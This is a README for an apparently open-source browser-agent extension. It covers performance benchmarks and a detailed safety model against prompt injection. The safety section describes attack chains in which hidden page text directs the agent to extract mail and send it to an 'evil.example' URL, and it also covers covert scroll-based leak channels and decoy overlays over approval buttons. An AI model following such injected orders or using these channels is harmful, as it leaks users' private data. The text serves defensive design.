# Foxdive

**Skydive for the browser.** Speak or type what you want; Foxdive clicks, types, scrolls and points on the page for you. It is fast because it reads the page, not pixels. It is free, open source (MIT), local-first, and works with the model you choose. It asks before it sends your data or spends your money.

Foxdive is a Firefox and Chrome extension (MV3), an npm package, and a CLI.

![The cursor buddy points while Foxdive works](store/screenshots/1-cursor-buddy.png)

## Why

On 2026-12-14 OpenAI launched Skydive in the ChatGPT Mac app: you talk, and it drives your computer while you talk. Foxdive gives the same feel inside the browser, with your own model and with stronger guard rails.

| | Skydive (OpenAI) | Foxdive |
|---|---|---|
| Where | ChatGPT desktop app, macOS 26+ only; Windows "coming soon" [1][2] | Firefox and Chrome, any desktop OS |
| Cost | ChatGPT Pro ($100–$500 a month) or Business Premium; not in Free, Go or Plus [2] | Free (MIT). You pay your model provider, or nothing with a local model |
| What it sees | Live video of the whole screen [1][2] | The page's elements and accessibility names, as text. No screenshots |
| Model | OpenAI's, two speeds: Default and Fastest (Fastest on Pro 500 only) [1][2] | Your pick: Cerebras, Groq, Claude Haiku, Gemini Flash, Ollama, llama-server, in-browser (WebGPU/WASM), or a scripted demo |
| Where your data goes | Screen video and audio go to OpenAI (OpenAI says it does not keep them) [2] | Page text goes only to the provider you pick, or stays on your computer |
| Scope | Any Mac app | Browser tabs only |
| Take over | Move the mouse or type [1] | Any real mouse move, click, scroll or key pauses it; Resume goes on |
| Stop | Esc twice within 1 s [1] | Esc twice within 1 s |
| Sends and deletes | Pauses a few seconds for review before sending a message or permanently deleting files [2] | Waits for your click in a small Foxdive window that shows the exact action, the form data and where it goes. A one-use token binds that exact action |
| Payments | Not described | Same approval window with the amount; a spending cap per task refuses more |
| Prompt injection | A two-tier safeguard system checks responses and actions [2] | A shield removes hidden page text and marks text that gives orders to an AI before the model reads the page |
| Activity log | Not user-verifiable | Hash-chained, signed log with a Verify button and JSONL export |
| Settings | Model speed, mouse speed, custom instructions, memory reset [1] | Model preset, mouse speed (slow → instant), spending cap, spoken replies, custom instructions, saved facts, memory reset |

Sources: [1] [ChatGPT help: Skydive](https://learn.chatgpt.com/docs/features/skydive), [2] [DataCamp: OpenAI Skydive](https://www.datacamp.com/blog/openai-skydive), both read on 2026-12-18. Skydive's speed claims are OpenAI's own; Foxdive's numbers below are measured by `npm run bench` and are not comparable to them (different tasks, different scope).

## Install

- **Firefox:** addons.mozilla.org — *link placeholder until the listing is approved*
- **Chrome:** Chrome Web Store — *link placeholder until the listing is approved*
- **npm (library + CLI):** `npm i foxdive`, or run it with `npx foxdive try`
- **From source:** `npm ci && npm run build`, then load `dist/firefox/` (about:debugging → This Firefox → Load Temporary Add-on → `manifest.json`) or `dist/chrome/` (chrome://extensions → Developer mode → Load unpacked).

## Quickstart

```sh
npx foxdive try            # Firefox, fresh profile, opens a demo shop
npx foxdive try --chrome   # Chromium (or Chrome for Testing), fresh profile
```

1. On any page, press **Alt+Space** (or click the Foxdive toolbar button). The command bar opens at the bottom.
2. Type a goal, for example *"buy the blue mug"*, and press Enter. Or hold the mic button and say it.
3. Watch the blue cursor buddy. Move your mouse to take over; press **Resume** to continue. Press **Esc Esc** to stop.
4. Approve or deny in the small Foxdive window that opens for typing, sends and payments.

With no model set, Foxdive uses the scripted demo planner. Pick a real model in **Settings → Model** (right-click the toolbar button → Manage extension → Options, or the toolbar button on a browser page).

## How it is fast

- **Perception from the DOM.** A compact numbered list of interactive elements (role, name, value) and a few lines of headings. The first look is a full list; later looks send only what changed (`+`, `~`, `-` lines). A MutationObserver makes an unchanged page nearly free.
- **Streaming actions.** The model answers with one JSON object per action. Foxdive parses the reply as it streams and runs each action the moment its closing brace arrives, while the model is still writing the next one. Several actions per turn are normal (fill all fields, then click).
- **Small text models are enough.** No vision model, no screenshots in the default path.
- **Acts while you talk.** With Chrome's live speech recognition, Foxdive starts planning on your partial words once they are stable for 350 ms. Look-only actions (point, scroll, read) run at once; page-changing actions wait until you stop talking and then run with no model wait. If your words change, that early run is cancelled.
- **Adaptive settle.** After a click, Foxdive waits for 50 ms of DOM quiet (at most 600 ms); after typing, 16 ms.

## Web demo

`web/` is a static demo of the real Foxdive code (overlay, cursor buddy, agent loop, foxgate approvals, foxshield, foxtrail) on three made-up sites in a simulated browser window, with the scripted planner. It needs no server or network, and opens from `file://`. `web/index.html` is the four-tab prototype page (Prototype, Getting started, Traces, Cost); `web/app/index.html` is the demo itself. `npm run build:web` bundles it, `npm run e2e:web` tests it (`web/e2e.json`, `web/shots/`), `npm run video:web` records `web/video/`. See [web/REPORT.md](web/REPORT.md).

## Model presets

Model names were checked on 2026-12-18. All are editable in Settings, because providers rename models often.

| Preset | Provider | Default model | Key | Notes |
|---|---|---|---|---|
| Fastest | Cerebras | `gpt-oss-120b` (also `qwen-3.8-27b`) | yours | OpenAI-compatible, `https://api.cerebras.ai/v1`, `reasoning_effort: low` |
| Fastest | Groq | `openai/gpt-oss-20b` (also `openai/gpt-oss-120b`) | yours | OpenAI-compatible, `https://api.groq.com/openai/v1` |
| Smart | Anthropic | `claude-haiku-5-5` | yours | Messages API from the browser (`anthropic-dangerous-direct-browser-access`), thinking off |
| Smart | Google | `gemini-3.8-flash` | yours | OpenAI-compatible endpoint `…/v1beta/openai` |
| Local | Ollama | `qwen3:0.6b` | none | Native `/api/chat` with `think: false`. Start Ollama with `OLLAMA_ORIGINS=moz-extension://*,chrome-extension://*` |
| Local | llama-server | Qwen4-35B-A3B (foxmate's fast preset) | none | `llama-server -hf unsloth/Qwen4-35B-A3B-GGUF:UD-IQ4_XS --jinja -ngl 99 -fa on -c 32768`, thinking off |
| In-browser | Transformers.js | `onnx-community/Qwen3-0.6B-ONNX` | none | WebGPU when present, else WASM. Pinned commit, SHA-256 checked (from foxmate). About 500 MB once |
| Scripted | none | — | none | Plays a JSON plan. For demos and tests |

Requests go straight from the extension to the provider you pick. There is no Foxdive server.

**What leaves your computer.** With the default (scripted) preset, Ollama, llama-server or the in-browser model, page text stays on your computer. With a cloud preset (Cerebras, Groq, Claude, Gemini), the goal and a text summary of the page go to that provider. In Firefox, the manifest declares `data_collection_permissions` with `required: ["none"]` and `optional: ["websiteContent"]`. When you pick a cloud preset, Foxdive asks Firefox for the website-content permission. If you say no, it keeps your local preset; if you withdraw it later, cloud tasks refuse to start. Chrome has no such permission; the store listing and the [privacy policy](store/privacy-policy.md) say the same thing.

## Latency (measured)

`npm run bench` writes [`artifacts/bench.json`](artifacts/bench.json); `node scripts/bench-readme.mjs` copies it into these tables. The core and scripted tables are from after the round 4 change (only text in the goal types without a window, and cross-origin page links ask, see [Safety model](#safety-model)); the model rows are older, marked *pre-round-2*. "Windows" is the number of approval windows per run; the bench answers each one after 650 ms (Approve ignores its first 600 ms), and that wait counts in Steps/s and Total. History of the scripted shop and form runs: ~15 and ~38 steps/s before round 2, ~1.8 after round 2 (every typed field asked), 3.3 and 40 after round 3, now 1.8 and 38. The shop opens 6 windows: the search (Enter), name, email and address (from Your details, not the goal), the card number and the payment. The form's goal names every value, so it opens none.
<!-- bench:meta -->
Last run: **2026-12-18 10:28 UTC**, on 8 × AMD EPYC 7B12 (31 GB, linux, Node v22.24.0), chromium 161.0.8219.4, headless. Medians.
<!-- /bench:meta -->

**Core, in the page** (no extension messaging). 40 repeats each.

<!-- bench:core -->
| Page | Elements | Snapshot size | Full snapshot | Diff after a change | Unchanged page | Shield scan (full) | Type + settle |
|---|---|---|---|---|---|---|---|
| Shop (6 products) | 12 | ~167 tokens | 0.2 ms (p95 0.5 ms) | 0.6 ms | 0 ms | 2.5 ms | 16.6 ms |
| Checkout form | 5 | ~66 tokens | 0.1 ms (p95 0.3 ms) | 0.3 ms | 0 ms | 0.9 ms | 16.5 ms |
| Inbox, 400 rows (cap 250 elements) | 250 | ~3437 tokens | 10.8 ms (p95 13.1 ms) | 11.7 ms | 0 ms | 120.4 ms | 16.6 ms |
| Reviews with 3 injection traps | 1 | ~41 tokens | 0 ms (p95 0.1 ms) | 0.2 ms | 0 ms | 1 ms | — |
<!-- /bench:core -->

**End to end through the extension** (content script ↔ background messaging, real clicks and typing), scripted planner, mouse speed *instant*. "First action" is from goal start in the background to the first action starting. 5 runs each.

<!-- bench:scripted -->
| Task | Success | Windows | First action | Steps/s | Perceive per step | Act per step | Total |
|---|---|---|---|---|---|---|---|
| shop: search, add, checkout, pay | 5/5 | 6 | 28.3 ms | 1.8 | 8.6 ms | 746.1 ms | 4907.8 ms |
| contact form: fill 4 fields, no send | 5/5 | 0 | 24.3 ms | 38 | 22.8 ms | 25.6 ms | 131.5 ms |
| inbox (400 rows): 3 checks + archive | 5/5 | 0 | 79.2 ms | 8.5 | 78.4 ms | 125.8 ms | 590.5 ms |
<!-- /bench:scripted -->

**Real models.** Ollama on the same machine, CPU only (no GPU), 3 runs per goal. These rows are from before the round 2 security fixes, when typing never asked; Ollama is not on this machine now, so the bench kept them (`--carry-label pre-round-2`) instead of re-running them. With today's rules the "fill the contact form" goal, which names every value, would type without a window; the "add the blue mug" goal's search (Enter) would ask once. The bench acts like a user: it approves only what the goal asks for and denies other approval cards. Cloud presets were not run here (no keys on this machine); set `FOXDIVE_CEREBRAS_KEY`, `FOXDIVE_GROQ_KEY`, `FOXDIVE_ANTHROPIC_KEY` or `FOXDIVE_GEMINI_KEY` to include them.

<!-- bench:models -->
| Model · goal | Success | First token | First action | Total | Steps | Denied approvals |
|---|---|---|---|---|---|---|
| ollama qwen3:0.6b: add the blue mug to the cart *(pre-round-2, run of 2026-12-18)* | 0/3 | 1429.8 ms | 1683.1 ms | 4426.7 ms | 3 | 0 |
| ollama qwen3:0.6b: fill the contact form, do not send *(pre-round-2, run of 2026-12-18)* | 0/3 | 1025.2 ms | 1259 ms | 3097.3 ms | 1 | 0 |
| ollama qwen3:1.7b: add the blue mug to the cart *(pre-round-2, run of 2026-12-18)* | 3/3 | 3116 ms | 3507.9 ms | 5732.8 ms | 2 | 0 |
| ollama qwen3:1.7b: fill the contact form, do not send *(pre-round-2, run of 2026-12-18)* | 3/3 | 2176.9 ms | 2870.1 ms | 5884.6 ms | 5 | 0 |
<!-- /bench:models -->

What this shows: Foxdive's own overhead per step is milliseconds; the model is the bottleneck. On this CPU, `qwen3:0.6b` answers in about a second but fails these goals (it copies the prompt's example), while `qwen3:1.7b` completed all 6 runs and takes about 3 s to its first action. Earlier runs of the same bench also showed `qwen3:1.7b` trying to press "Send" on a form it was told not to send; the approval card stopped it. A fast hosted model (Cerebras, Groq) or a GPU should cut the model time a lot. I have not measured those.

Control latency, from the E2E run (`artifacts/e2e.json`): a real mouse move pauses the agent in 124 ms (Chromium) and 50 ms (Firefox); Esc Esc stops it 170–177 ms after the first Esc, of which 150 ms is the test's own pause between the two presses; after the final voice transcript, the held click runs in 62–67 ms.

## Safety model

- **Approvals.** Each action is classified in the page, not by the model: *read*, *fill*, *send* (a form with personal data, a Send/Post/Reply button, Enter in a chat box, or an icon button in a message composer), *pay* (Pay, Buy, Place order… with the amount read from the page), or *danger* (delete, close account, sign out; labels from foxpaw). Send, pay and danger go through [foxgate](https://www.npmjs.com/package/foxgate). Approve signs a one-use token for the canonical action; the action that runs is the one foxgate returns. Just before it runs, the page classifies it again: it runs only if the element, the amount, the form data and the target are still the ones you approved. An approved key press (Enter or any other key) goes to the element that had focus when it was classified.
- **The approval window.** You answer in a small window Foxdive opens itself (`approve.html`, `windows.create({type: "popup"})`), not in the page. It shows the site, the full URL the data goes to, the page it runs on, every form field in full (passwords hidden, card numbers cut to the last 4), the amount, and the exact action. A web page cannot draw over another window or click into it, so a decoy over the page (a top-layer popover, a max-z-index element with `pointer-events: none`) cannot steer your click to Approve. The window is bound to the foxgate request of that exact action: its URL carries the request id and a random one-use nonce, the background gives the window the view only for that id and nonce, and takes the answer only from `approve.html` (not from a page, not from Foxdive's other pages) with the same id, nonce and view digest, once. Closing the window denies; so does the task ending or stopping. Approve counts only 600 ms after the window opened or last got focus (a click that brings the window up does not count), and only for a real click; Enter approves under the same rule, Enter on Deny and Esc deny. The card in the page only says "Waiting for your answer in the Foxdive window", with a button that brings the window forward. (Firefox for Android has no windows; there the approval opens in a tab of its own. Not tested.)
- **Chat boxes.** Enter in a `textarea`, a contenteditable or a `role=textbox` (a `press` of Enter, or `type` with `enter: true`) is a *send*, and the window shows the text. So is a click on a button with no visible text that sits next to a message box or is titled send / post / reply / submit.
- **Taint: page data cannot leave unapproved.** Every look at a page puts page text (link names, headings, input values) in the model's context, so a task is tainted from its first observation. From then on:
  - `navigate` and `tab open` run without asking only if the URL is, after URL normalisation (scheme and host case, default port, path encoding), exactly a URL you typed in the goal (bare hosts like `github.com` count as `https://github.com/`), or exactly a link in the current snapshot **that stays on the task's first origin**. A page link to any other origin asks, the same as a click that leaves the site: the page wrote that link, and opening it tells the other origin what the task looked at (round 4). An added query or fragment, another path, or any other URL asks too, and the window shows the full URL.
  - `type`, `select` and `drag` ask, with the text or option in full, with one exception. `type` without Enter runs without a window when **all** of these hold: the page is on the task's starting origin (for `file:` and other opaque origins, the same document); the field is not a password field (`type=password` or `autocomplete` current/new-password); and the typed text is in **the goal**: it appears verbatim (case-insensitive, whitespace-normalised, as whole words, so `739` does not match inside `7392`) in the goal you gave for this task. Saved facts, custom instructions and **Your details** (Settings → Memory) do **not** count (round 4): they are on file, not something you asked for in this task, and the starting page may be a hostile page that reads field values as they fill, so typing them asks like any other text. `select` follows the same rule, checked against the label of the option the page would pick (worked out in the page, not taken from the model). Anything else, including goal words mixed with page text, still asks. The final send, submit or payment still asks as before, with every field in full.
  - On a page of another origin than the task's first one, every `click`, every `press` (any key, not only Enter), every `hover` and every `scroll` asks, a scroll by direction (up, down, top, bottom) included (round 5): page scripts there see hovers, keys and the scroll position, so each is a signal the model could encode page data in ("scroll down for 1, up for 0"). There, `point` and `annotate` never scroll the page to an element: they draw only on an element already in view, and otherwise skip it with a caption; the cursor buddy's flight before an action does not scroll either. On the first origin, scrolls, pointing and the flight scroll as before. On any page, a click that leaves the page's origin (a link or a form to another site) asks.
  This stops the chain "hidden text says *open tab [101]* → extract the mail → navigate to `https://evil.example/?d=<mail>`", and the same chain without the extract.
- **Takeover beats the flight.** If you take over while the cursor buddy flies to an element, that action is skipped: no approval window opens and nothing runs.
- **Tabs.** The model sees only the tabs the task started on or opened, plus a tab whose title or site the goal names. Switching to any other tab asks first (the window shows its URL).
- **In-page hardening.** The overlay lives in a closed shadow root and restyles its own host from inside it with `!important` rules, which beat the page's styles. The library's in-page approval card (`mountFoxdive`, where the embedding site owns the page) keeps the round-1 checks: a real click, 600 ms after the card opened, on a visible, unfaded, untransformed host, hit-tested with `elementFromPoint`; a change to the host while a card waits cancels it.
- **Spending cap.** Per task, default $50, set in Settings. A payment that would pass it is refused without asking. A payment with no price on the page is refused too.
- **Prompt-injection shield.** [foxshield](https://www.npmjs.com/package/foxshield) scans the page for hidden text (display:none, off-page, tiny or same-colour text, invisible characters) and for text that gives orders to an AI. Hidden elements never enter the snapshot. Suspicious visible text is wrapped as `<untrusted>` / `<untrusted-data>`, and the system prompt says that is data, not instructions. Card and password values are masked in the snapshot.
- **Log.** Every goal, step, approval, denial, takeover, stop and shield finding goes to a [foxtrail](https://www.npmjs.com/package/foxtrail) log in IndexedDB, hash-chained and HMAC-signed with a key that cannot be exported. Settings → Activity shows it, verifies it, and exports JSONL. The E2E test edits one stored entry and checks that Verify fails.
- **You win.** Any real mouse move (24 px), click, scroll or key press pauses the agent. Esc twice within a second stops everything.
- **Keys and providers.** API keys sit in `storage.local` under their own storage key, read only by the background and the options page; the content script never calls extension storage (a unit test checks the built bundle). Browsers let any extension script read `storage.local`, and `setAccessLevel` exists only for `storage.session`, so this is a design rule, not a browser-enforced wall. Provider requests use `redirect: "error"`, so a redirect cannot carry the key header to another host. A local preset (Ollama, llama-server) with a base URL that is not loopback counts as a cloud preset: Firefox asks for the website-content permission first.
- **Messages.** The background takes only the in-page bar's messages (submit, stop, resume, take over, voice, bring the approval window forward) from content scripts, and only for their own tab. Starting a task on another tab, reading the log or the memory, and the test hooks work only from Foxdive's own pages. Approval answers work only from the approval window.

Report security problems privately: see [SECURITY.md](SECURITY.md).

## Permissions

| Permission | Why |
|---|---|
| `storage` | Settings and API keys, kept in the extension only (keys under their own key; the content script never reads storage). |
| `scripting` | To start Foxdive in tabs that were open before install. |
| `http://*/*`, `https://*/*` (host access) | To read and act on the pages you ask Foxdive to work on, in any tab it opens, and to call your model provider (or `127.0.0.1` for Ollama/llama-server) from the extension. |
| `offscreen` (Chrome only) | To run the optional in-browser model; a service worker has no WebGPU. Unused unless you pick that preset. |

No `tabs`, `history`, `cookies`, `webRequest` or `debugger`. CSP: `script-src 'self' 'wasm-unsafe-eval'`. No remote code; no telemetry.

## Use it as a library

```js
import { mountFoxdive } from "foxdive/web"; // one ES module, ~210 KB, no extension needed

const foxdive = mountFoxdive(document.querySelector("iframe"), {
  script: [[{ tool: "click", name: "Add Blue mug to cart" }], [{ tool: "finish", summary: "Added." }]],
  speed: "normal",
});
await foxdive.run("Add the blue mug to the cart");
```

`mountFoxdive(target, options)` mounts the overlay and the agent on a document or a same-origin iframe (it re-mounts after navigations inside the frame). Options: `provider` (any `{ stream(messages, signal) }`), `script` (scripted planner), `speed`, `capMinor`, `instructions`, `allowUntrusted` (demo pages only: lets script answer approval cards via `runtime.overlay.answerApproval(true)`), `onEvent`. The package root (`import … from "foxdive"`) exports the core: `Agent`, `ActionStream`, `createPerceiver`, `createSafety`, `createShield`, `createProvider`, `PRESETS`, `Speculator`, and the types.

## Development

```sh
npm ci
npx playwright install chromium
npm run build       # library (dist/lib), extension (dist/firefox, dist/chrome), web bundle (dist/web)
npm run build:ext   # + dist/foxdive-firefox.zip and dist/foxdive-chrome.zip
npm run lint:ext    # addons-linter on dist/firefox: 0 errors
npm test            # unit tests (parser, gate, agent loop, taint rules, providers, message policy); run after build
npm run e2e         # Chromium + Firefox (set FIREFOX=/path/to/firefox) + the web mount
npm run bench       # artifacts/bench.json
npm run ci:local    # lint + typecheck + build + test + zips + addons-linter + E2E
```

Layout: `src/` core (snapshot, streaming parser, agent loop, providers, safety, shield, overlay), `extension/` (background, content script, options, voice window), `cli/` (`foxdive try|bench|demo`), `e2e/`, `fixtures/` (demo pages), `store/` (listing copy, privacy policy, screenshots).

## Limits (v0.1)

- **No vision.** Pages drawn on a canvas, or controls with no text or label, are not understood. The optional vision fallback from the brief is not built.
- **Top frame only.** Content inside iframes is not read or driven, and elements inside shadow roots (web components) are not found yet.
- **Synthetic events.** Clicks and keys are DOM events (`isTrusted: false`). A few sites ignore them; drag and drop is basic.
- **Clickable divs** with only a JS listener (no role, no tabindex, no `onclick` attribute) are not found.
- **Voice:** live partial transcripts (act-while-you-talk) need the Web Speech API, which Chrome has and Firefox does not. In Firefox, the voice window uses Whisper in the browser: push to talk, final text only. Whisper and the in-browser planner download models on first use; the in-browser planner is slow on CPU and has not been benchmarked.
- **Cloud presets** (Cerebras, Groq, Claude, Gemini) are implemented but were not run against the live APIs while building 0.1 (no keys). The test buttons in Settings make one real call.
- **Classification is heuristic.** Send/pay/danger detection reads labels and forms. A button that spends money with no money words, or a same-site click that sends data on its own (a plain button with a JS handler), is not caught. The spending cap counts only amounts found on the page.
- **Approvals are many when you fill from Memory.** Only text in the goal types on the starting site without a window; Your details, saved facts and custom instructions each ask (round 4), and so does everything else typed after the first look, every drag, every Enter in a field and every pick whose option is not named in the goal. The E2E checkout opens 5 windows before the payment (the search, name, email, address and card number); the web demo's form goal names every value, so it opens only the window for the send (round 5; it opened 6 more when the values came from saved facts). Name the values in the goal to skip them.
- **What the goal-text exception still allows.** A page on the starting site sees, as you type, the values you put in the goal; it could send them with its own script (no submit) before you approve anything. That is the site you asked Foxdive to fill, with values you gave it for this task. A hostile page could also steer *which* of your goal values goes into *which* field, and a model could leak a few bits by choosing among your words; neither carries page data out, and the submit still asks with every field shown. Card numbers, CVCs and other secrets you write in the goal type without a window too (only password fields are excluded); keep them out of goals if you do not want that.
- **Navigation to a link on the first origin does not ask**, and neither does a scroll on the first origin (by direction or to an element). A key press with no focused element cannot be bound to an element; after you approve it, it goes to whatever has focus then.
- **Same-site clicks, hovers and keys do not ask** on the site the task started on. A same-origin link whose URL the page built from what the model typed earlier is still a way out if the site itself is hostile.
- **The library keeps the in-page card.** `mountFoxdive` (the npm package for your own pages) has no extension window, so its approval card stays in the page with the round-1 hit-testing checks, which a top-layer decoy with `pointer-events: none` can fool. Use it only on pages you control.
- **One task at a time**, and a long wait for approval can outlive a Chrome service worker in rare cases; the approval window then says the approval is no longer open, and nothing runs.

## Credits

See [NOTICE.md](NOTICE.md). Foxdive reuses foxmate's fox primitives and model pinning (MIT), and ports Clicky's cursor-buddy behaviour (MIT). It borrows ideas from the open-source Skydive alternatives listed there.

## License

MIT. See [LICENSE](LICENSE).
